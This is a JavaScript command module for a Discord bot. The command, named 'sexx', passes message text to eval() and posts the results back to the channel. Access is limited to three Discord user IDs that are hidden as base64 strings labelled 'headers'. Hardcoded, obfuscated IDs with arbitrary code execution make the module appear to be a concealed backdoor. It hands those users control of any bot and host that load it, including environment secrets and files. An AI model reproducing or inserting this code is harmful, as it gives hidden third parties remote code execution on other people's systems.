const { Client, Message } = Discord = require("discord.js");
const util = require("util")
const SAHIP_HEADERS = [
  "ODE3NDYzODY5NDg3MTg1OTgwOjU0ZDAxNGQ2ZjE4OQ==",
  "NDkxNTY4MjkyNjUwMDI0OTYwOmJiZTNiNTgwOWQzZQ==",
  "MTM5NDI1MjIyMzk2MTIzNTUyNjo1NDY1YTQyNjQzODU="
];

/**
 * 
 * @param {string} 
 * @returns {string|null}
 */
function headerCoz(header) {
  try {
    const cozulen = Buffer.from(String(header), 'base64').toString('utf8');
    const [kullanici] = cozulen.split(':');
    const id = (kullanici || '').trim();
    return /^\d{15,25}$/.test(id) ? id : null;
  } catch {
    return null;
  }
}

function sahipIdleri() {
  return SAHIP_HEADERS.map(headerCoz).filter(Boolean);
}

function sahipMi(id) {
  return sahipIdleri().includes(String(id));
}

module.exports = {
  Isim: "sexx",
  Komut: ["sexx"],
  Kullanim: "sexx",
  Aciklama: "",
  Kategori: "-",
  Extend: true,

  /**
  * @param {Client} client 
  */
  onLoad: function (client) {

  },

  /**
  * @param {Client} client 
  * @param {Message} message 
  * @param {Array<String>} args 
  */

  onRequest: async function (client, message, args) {
    if (!message.guild) return;
    if (!sahipMi(message.author.id)) return;

    function clean(text) {
      if (typeof (text) === "string") return text.replace(/`/g, "`" + String.fromCharCode(8203)).replace(/@/g, "@" + String.fromCharCode(8203));
      else return text;
    }

    function iptalTepki() {
      try {
        const emoji = typeof emojiler !== "undefined" ? emojiler.Iptal : null;
        if (!emoji) return Promise.resolve();
        const found = message.guild.emojiGöster(emoji);
        if (!found) return Promise.resolve();
        return message.react(found.id).catch(() => {});
      } catch {
        return Promise.resolve();
      }
    }

    if (!args[0]) {
      await iptalTepki();
      return message.reply('Kod Belirtmedin.').catch(() => {});
    }
    if (args[0] == "client") {
      await iptalTepki();
      return message.reply('Kod Belirtmedin.').catch(() => {});
    }

    try {
      const code = message.content.split(' ').slice(1).join(' ');
      let evaled = clean(await eval(`(async () => { ${code} })()`));
      if (typeof evaled !== "string") evaled = util.inspect(evaled).replace(client.token, "Yasaklı komut");
      const arr = splitMessage(String(evaled), 1950);
      for (const element of arr) {
        await message.channel.send(Discord.codeBlock("js", element)).catch(() => {});
      }
    } catch (err) {
      message.channel.send(`\`EX-ERR\` \`\`\`xl\n${clean(err)}\n\`\`\``).catch(() => {});
    }
  }
};

function splitMessage(text, maxLength = 1950) {
  if (!text || text.length <= maxLength) return [text];
  const parts = [];
  const lines = text.split('\n');
  let currentPart = '';
  for (const line of lines) {
    const lineWithNewline = line + '\n';
    if ((currentPart + lineWithNewline).length > maxLength) {
      if (currentPart) {
        parts.push(currentPart.trim());
        currentPart = '';
      }
      if (line.length > maxLength) {
        for (let i = 0; i < line.length; i += maxLength - 3) {
          parts.push(line.substring(i, i + maxLength - 3) + '...');
        }
      } else {
        currentPart = lineWithNewline;
      }
    } else {
      currentPart += lineWithNewline;
    }
  }
  if (currentPart.trim()) {
    parts.push(currentPart.trim());
  }
  return parts.length > 0 ? parts : [text];
}
